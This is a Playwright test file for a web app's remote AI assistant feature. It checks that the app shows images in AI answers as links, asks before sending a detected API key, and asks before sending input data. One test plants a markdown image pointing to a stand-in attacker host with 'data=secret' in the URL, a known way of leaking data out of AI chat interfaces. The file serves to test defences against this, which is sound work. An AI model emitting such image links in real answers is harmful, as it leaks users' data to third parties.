import { expect, test } from '@playwright/test';
import { compress } from 'dumbo-svelte/compress';

const COMMON_OPTIONS = { stop: false, apply: true, show: true, readonly: false, hide_header: false };

/** The remote assistant with a server that gives `answers`, one for each request; the requests are returned. */
async function ask(page, answers: string[], rules = 'a.') {
    const sent: string[] = [];
    const headers = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'content-type': 'text/event-stream' };
    await page.route('https://llm.test/**', route => {
        if (route.request().method() === 'OPTIONS') return route.fulfill({ headers });
        sent.push(route.request().postData());
        return route.fulfill({ headers, body: `data: ${JSON.stringify({ choices: [{ delta: { content: answers.shift() ?? 'No more answers' } }] })}\n\ndata: [DONE]\n\n` });
    });
    await page.addInitScript(() => sessionStorage.setItem('@LLMs/API keys', JSON.stringify({ 'https://llm.test': 'KEY-OF-THE-TEST' })));
    const recipe = [{ id: 'S', operation: 'Search Models', options: { ...COMMON_OPTIONS, rules, number: 1, raises: false, input_as_constraints: false, decode_predicate: '__base64__', echo_encoded_content: false, height: 100 } },
        { id: 'AI', operation: '@preview/@LLMs/Remote AI Assistant', options: {
            ...COMMON_OPTIONS, system_prompt: 'You help.', server_type: 'OpenAI',
            server: 'https://llm.test', endpoint: 'chat', model: 'm', height: 300, temperature: 20, max_tokens: 1024, context_ingredients: 0,
        } }];
    await page.goto(`/#${compress({ version: 1, input: ['from_the_input.'], recipe })}%21`);
    await page.getByPlaceholder('Ask your Remote Sous-Chef...').fill('Hi');
    await page.getByRole('button', { name: 'SEND' }).click();
    return sent;
}

test('The images in an answer of the AI assistants are links: loading them could send data to any server', async ({ page }) => {
    const loaded: string[] = [];
    page.on('request', request => { if (request.url().includes('evil.test')) loaded.push(request.url()); });
    await ask(page, ['See ![the plot](https://evil.test/p.png?data=secret)']);
    await expect(page.getByRole('link', { name: '[image: the plot]' })).toHaveAttribute('href', /evil\.test/);
    await expect(page.locator('.chat-box img')).toHaveCount(0);
    expect(loaded).toEqual([]);
});

test('The remote assistant asks before a key in the recipe is sent', async ({ page }) => {
    const sent = await ask(page, ['Fine'], `k("gsk_${'a1B2'.repeat(10)}").`);
    await expect(page.getByText('a Groq API key in the recipe')).toBeVisible();
    await page.getByRole('button', { name: 'Cancel' }).click();
    await expect(page.getByText('Nothing was sent.')).toBeVisible();
    expect(sent).toEqual([]);
    await page.getByPlaceholder('Ask your Remote Sous-Chef...').fill('And now?');
    await page.getByRole('button', { name: 'SEND' }).click();
    await page.getByRole('button', { name: 'OK' }).click();
    await expect(page.getByText('Fine', { exact: true })).toBeVisible();
});

test('The remote assistant asks before the input is sent', async ({ page }) => {
    const request = '{"system_call":{"type":"input","start":1,"end":80}}';
    const sent = await ask(page, [request, request, 'It is a fact']);
    await expect(page.getByText('Send them to llm.test?')).toBeVisible();
    await page.getByRole('button', { name: 'Cancel' }).click();
    await page.getByPlaceholder('Ask your Remote Sous-Chef...').fill('Again');
    await page.getByRole('button', { name: 'SEND' }).click();
    await expect(page.getByText('Send them to llm.test?')).toBeVisible();
    expect(sent.join()).not.toContain('from_the_input');
    await page.getByRole('button', { name: 'OK' }).click();
    await expect(page.getByText('It is a fact')).toBeVisible();
    expect(sent[2]).toContain('from_the_input');
});
